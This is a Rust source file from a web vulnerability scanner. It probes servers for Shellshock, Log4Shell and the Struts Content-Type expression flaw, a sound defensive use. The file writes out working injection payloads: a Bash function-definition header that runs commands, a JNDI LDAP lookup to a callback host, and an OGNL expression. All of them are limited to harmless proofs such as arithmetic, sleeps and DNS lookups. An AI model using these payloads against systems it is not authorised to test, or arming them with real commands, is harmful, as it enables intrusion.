//! Probes for named server vulnerabilities: Shellshock (CVE-2014-6271),
//! Log4Shell (CVE-2021-44228) and the Struts Content-Type header
//! expression evaluation (CVE-2017-5638 family). Each probe only proves
//! that the server evaluated it: arithmetic that comes back in the
//! response, a bounded sleep, or a name lookup at the project's
//! Collaborator. Nothing is read, written or started beyond that. The
//! names are WebProbe's own, so, like every WebProbe probe, they run only
//! with "WebProbe extra checks" on.

use std::time::Duration;

use super::*;

pub const SHELLSHOCK_ISSUE: &str = "Shellshock command injection";
pub const LOG4SHELL_ISSUE: &str = "Log4Shell remote code execution";
pub const STRUTS_ISSUE: &str = "Struts Content-Type header remote code execution";
pub const LOG4SHELL_ID: &str = "active.log4shell";

/// Two factors whose product is not in the probe, so a response that only
/// echoes the request can never hold it. Small enough that the product fits
/// the 32-bit integers of the Struts expression language.
fn factors() -> (u64, u64) {
    use rand::Rng;
    let mut rng = rand::thread_rng();
    (rng.gen_range(1_000..10_000), rng.gen_range(1_000..10_000))
}

// ---------------------------------------------------------------- Shellshock

/// The headers a CGI gateway copies into the environment of the script.
const SHELLSHOCK_HEADERS: [&str; 3] = ["User-Agent", "Referer", "X-WebProbe-Check"];

/// The two sleeps of the time-based pass, in seconds: two different ones,
/// so that one slow response is not a finding.
const SHELLSHOCK_DELAYS: [u64; 2] = [5, 8];

fn shellshock_probe(req: &str, command: &str) -> Vec<u8> {
    let payload = format!("() {{ :;}}; {command}");
    SHELLSHOCK_HEADERS
        .iter()
        .fold(req.as_bytes().to_vec(), |raw, name| {
            util::replace_or_add_header(&raw, name, &payload)
        })
}

/// One timed Shellshock probe: the sleep it asked for, and how long the
/// answer took (`None` when no response came).
fn timed_sleep(cx: &ScanCtx, seconds: u64) -> (Vec<u8>, Option<(Vec<u8>, u64)>) {
    let probe = shellshock_probe(&cx.req, &format!("/bin/sleep {seconds}"));
    let timed = cx.exchange_timed(&probe, Duration::from_secs(seconds + 15));
    bump_progress(&cx.shared);
    let answer = timed.and_then(|(up, timing)| {
        up.resp
            .filter(|_| !timing.timed_out)
            .map(|r| (r, timing.elapsed_ms))
    });
    (probe, answer)
}

/// The time-based proof: both sleeps delay the answer by at least as long
/// as asked, and the same request without a sleep does not.
fn shellshock_delay(cx: &ScanCtx) -> Option<(Vec<u8>, Vec<u8>)> {
    let [short, long] = SHELLSHOCK_DELAYS;
    // Beside the other requests first: most targets do not sleep.
    let look = shellshock_probe(&cx.req, &format!("/bin/sleep {short}"));
    let late = |p: &crate::scan::timing::Probe| p.timed_out || p.elapsed_ms >= short * 1000;
    if !(cx.may_delay(&look, Duration::from_secs(short + 15), &late)).0 || cx.stopped() {
        return None;
    }
    // A target that is already this slow cannot be judged by time.
    let reference_ms = cx
        .reference(cx.baseline.elapsed_ms, Duration::from_secs(short + 15))
        .filter(|ms| *ms < short * 500)?;
    let (_, first) = timed_sleep(cx, short);
    if first?.1 < short * 1000 || cx.stopped() {
        return None;
    }
    let (_, control) = timed_sleep(cx, 0);
    if control?.1 >= short * 500 + reference_ms || cx.stopped() {
        return None;
    }
    let (probe, second) = timed_sleep(cx, long);
    let (resp, elapsed) = second?;
    (elapsed >= long * 1000).then_some((probe, resp))
}

pub struct Shellshock;

impl RequestCheck for Shellshock {
    fn id(&self) -> &'static str {
        "active.shellshock"
    }
    fn issue(&self) -> &'static str {
        SHELLSHOCK_ISSUE
    }
    fn scope(&self) -> Scope {
        Scope::Request
    }
    fn run(&self, cx: &ScanCtx) {
        if cx.stopped() || !cx.runs(self.issue()) {
            return;
        }
        let (a, b) = factors();
        let proof = format!("wpss{}", a * b);
        let probe = shellshock_probe(
            &cx.req,
            &format!("echo Content-Type: text/plain; echo; echo wpss$(({a}*{b}))"),
        );
        let answer = burp_send(cx, &probe);
        let echoed = answer.filter(|r| String::from_utf8_lossy(r).contains(&proof));
        let (probe, resp, confidence, how) = if let Some(resp) = echoed {
            (
                probe,
                resp,
                "Certain",
                format!(
                    "The response holds <b>{proof}</b>, the result of the arithmetic that the header asked the shell to do."
                ),
            )
        } else {
            if cx.stopped() {
                return;
            }
            let Some((probe, resp)) = shellshock_delay(cx) else {
                return;
            };
            let [short, long] = SHELLSHOCK_DELAYS;
            (
                probe,
                resp,
                "Firm",
                format!(
                    "The response was delayed by at least {short} and then {long} seconds when the header asked the shell to sleep that long, and was not delayed when it asked for no sleep."
                ),
            )
        };
        let mut i = mk(
            "high",
            self.issue(),
            &cx.entry,
            format!(
                "A shell function definition sent in the User-Agent, Referer and X-WebProbe-Check headers was followed by a command, and the server ran the command (CVE-2014-6271 family). {how} This happens when a web server hands request headers to a vulnerable version of Bash, usually through CGI. An attacker can run any command as the web server's user. Update Bash, and do not start a shell from request handlers."
            ),
        );
        i.confidence = confidence.into();
        cx.report(vec![
            i.with_evidence(vec![ScanEvidence::new(&probe, Some(&resp))]),
        ]);
    }
}

// ---------------------------------------------------------------- Log4Shell

/// (slot, header) of the places a payload goes; "query" is the values of
/// the query string and "body" the values of the request body.
const LOG4SHELL_PLACES: [(&str, &str); 6] = [
    ("ua", "User-Agent"),
    ("referer", "Referer"),
    ("xff", "X-Forwarded-For"),
    ("apiver", "X-Api-Version"),
    ("query", "query string"),
    ("body", "request body"),
];

/// The most body values one probe replaces.
const LOG4SHELL_BODY_VALUES: usize = 40;

/// Whether `p` is a value of the request body: a form field, a JSON
/// value, a multipart part that is not a file, or the text of an XML
/// element. Values held inside another value are left alone.
fn is_body_value(p: &InsertionPoint) -> bool {
    p.parent.is_none()
        && matches!(
            p.kind,
            IpKind::Body
                | IpKind::Json(_)
                | IpKind::Multipart { filename: None, .. }
                | IpKind::XmlParam { .. }
        )
}

/// The body values of `req`, in the order they stand in it.
fn body_values(req: &str) -> Vec<InsertionPoint> {
    crate::scan::insertion::insertion_points(req)
        .into_iter()
        .filter(is_body_value)
        .collect()
}

/// The request with every body value replaced by `value`, or `None` when
/// the body has no value to replace. The values are found again after
/// each one is written, because writing one moves those after it.
fn with_body_values(req: &str, value: &str) -> Option<String> {
    let count = body_values(req).len().min(LOG4SHELL_BODY_VALUES);
    if count == 0 {
        return None;
    }
    let mut out = req.to_string();
    for n in 0..count {
        let points = body_values(&out);
        // The body no longer reads the same way: keep what is written.
        let Some(point) = points.get(n) else { break };
        out = crate::scan::insertion::inject_payload(&out, point, value);
    }
    Some(out)
}

/// The Collaborator slots the check wants for `req`: one per place, so a
/// lookup says which place the server logged.
pub fn log4shell_slots(req: &[u8]) -> Vec<String> {
    let line = req.split(|&b| b == b'\n').next().unwrap_or_default();
    let has_body_values = || !body_values(&String::from_utf8_lossy(req)).is_empty();
    LOG4SHELL_PLACES
        .iter()
        .filter(|(slot, _)| *slot != "query" || line.contains(&b'?'))
        .filter(|(slot, _)| *slot != "body" || has_body_values())
        .map(|(slot, _)| format!("#log4shell:{slot}"))
        .collect()
}

/// Whether a payload name can be looked up by the target: the built-in
/// listeners' `.local` names cannot, so they do not count as a
/// configured Collaborator.
pub(super) fn reachable(domain: &str) -> bool {
    !domain.is_empty() && !domain.trim_end_matches('.').ends_with(".local")
}

/// The request with every query value replaced by `value`.
fn with_query_values(req: &[u8], value: &str) -> Option<Vec<u8>> {
    let end = req.windows(2).position(|w| w == b"\r\n")?;
    let line = std::str::from_utf8(&req[..end]).ok()?;
    let mut parts = line.splitn(3, ' ');
    let (method, target, version) = (parts.next()?, parts.next()?, parts.next()?);
    let (path, query) = target.split_once('?')?;
    let encoded: String = value
        .bytes()
        .map(|b| match b {
            b if b.is_ascii_alphanumeric() => char::from(b).to_string(),
            b => format!("%{b:02X}"),
        })
        .collect();
    let query: Vec<String> = query
        .split('&')
        .map(|kv| {
            let name = kv.split('=').next().unwrap_or("");
            format!("{name}={encoded}")
        })
        .collect();
    let mut out = format!("{method} {path}?{} {version}", query.join("&")).into_bytes();
    out.extend_from_slice(&req[end..]);
    Some(out)
}

pub struct Log4Shell;

impl RequestCheck for Log4Shell {
    fn id(&self) -> &'static str {
        LOG4SHELL_ID
    }
    fn issue(&self) -> &'static str {
        LOG4SHELL_ISSUE
    }
    fn scope(&self) -> Scope {
        Scope::Request
    }
    fn run(&self, cx: &ScanCtx) {
        if cx.stopped() || !cx.runs(self.issue()) {
            return;
        }
        let payloads: Vec<(&str, &str, &str, &str)> = LOG4SHELL_PLACES
            .iter()
            .filter_map(|&(slot, place)| {
                let key = format!("#log4shell:{slot}");
                cx.oob
                    .iter()
                    .find(|(k, _, domain)| *k == key && reachable(domain))
                    .map(|(_, token, domain)| (slot, place, token.as_str(), domain.as_str()))
            })
            .collect();
        if payloads.is_empty() {
            // Once per scan run: every audited request would say the same.
            if cx
                .state()
                .openapi_hosts
                .lock()
                .insert("log4shell|skipped".into())
            {
                cx.shared.log(
                    "Scanner: Log4Shell check skipped, no Collaborator server is configured (or it gave no payload)",
                );
            }
            return;
        }
        let value = |slot: &str, domain: &str| format!("${{jndi:ldap://{domain}/{slot}}}");
        let mut probe = cx.req.as_bytes().to_vec();
        // The body values go in a request of their own: a body the server
        // refuses must not hide the payloads in the headers and the query.
        let mut body_probe: Option<(Vec<u8>, Option<Vec<u8>>)> = None;
        for &(slot, place, _, domain) in &payloads {
            let payload = value(slot, domain);
            if slot == "body" {
                body_probe =
                    with_body_values(&cx.req, &payload).map(|req| (req.into_bytes(), None));
            } else if slot == "query" {
                if let Some(changed) = with_query_values(&probe, &payload) {
                    probe = changed;
                }
            } else {
                probe = util::replace_or_add_header(&probe, place, &payload);
            }
        }
        let resp = burp_send(cx, &probe);
        if let Some((req, body_resp)) = &mut body_probe {
            if cx.stopped() {
                return;
            }
            *body_resp = burp_send(cx, req);
        }
        for (slot, place, token, domain) in payloads {
            let (sent, answer) = match (slot, &body_probe) {
                ("body", Some((req, body_resp))) => (req, body_resp),
                // The body had no value to replace: nothing was sent for it.
                ("body", None) => continue,
                _ => (&probe, &resp),
            };
            let shown = util::html_encode(&value(slot, domain));
            let mut issue = mk(
                "high",
                self.issue(),
                &cx.entry,
                format!(
                    "A lookup expression in the {place} made the server resolve a name at the Collaborator (CVE-2021-44228, Log4Shell). The payload was <b>{shown}</b>. A logging library that evaluates such expressions can be made to load and run code from a server the attacker controls. Update Log4j to a fixed release and check every service that logs request data."
                ),
            );
            issue.confidence = "Firm".into();
            issue.insertion_point = place.into();
            let issue = issue.with_evidence(vec![ScanEvidence::new(sent, answer.as_deref())]);
            cx.shared
                .oob
                .register(token.to_string(), Some("DNS"), issue);
        }
    }
}

// ---------------------------------------------------------------- Struts

/// The response header the probe asks the server to set.
const STRUTS_HEADER: &str = "X-WebProbe-Struts";

pub struct StrutsContentType;

impl RequestCheck for StrutsContentType {
    fn id(&self) -> &'static str {
        "active.struts-content-type"
    }
    fn issue(&self) -> &'static str {
        STRUTS_ISSUE
    }
    fn scope(&self) -> Scope {
        Scope::Request
    }
    fn run(&self, cx: &ScanCtx) {
        if cx.stopped() || !cx.runs(self.issue()) {
            return;
        }
        // Both ways the framework marks an expression.
        for mark in ['%', '$'] {
            if cx.stopped() {
                return;
            }
            let (a, b) = factors();
            let expression = format!(
                "{mark}{{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('{STRUTS_HEADER}',\"\"+({a}*{b}))}}.multipart/form-data"
            );
            let probe = util::replace_or_add_header(cx.req.as_bytes(), "Content-Type", &expression);
            let Some(resp) = burp_send(cx, &probe) else {
                continue;
            };
            let got = util::get_header(&util::parse_http(&resp).headers, STRUTS_HEADER);
            if got.is_none_or(|v| v.trim() != (a * b).to_string()) {
                continue;
            }
            let mut i = mk(
                "high",
                self.issue(),
                &cx.entry,
                format!(
                    "An expression in the Content-Type header was evaluated by the server: the response carries the header <b>{STRUTS_HEADER}: {}</b>, the result of the arithmetic in the expression (CVE-2017-5638 family). The same flaw lets an attacker run any code in the application server. Update Apache Struts to a fixed release.",
                    a * b
                ),
            );
            i.confidence = "Certain".into();
            cx.report(vec![
                i.with_evidence(vec![ScanEvidence::new(&probe, Some(&resp))]),
            ]);
            return;
        }
    }
}
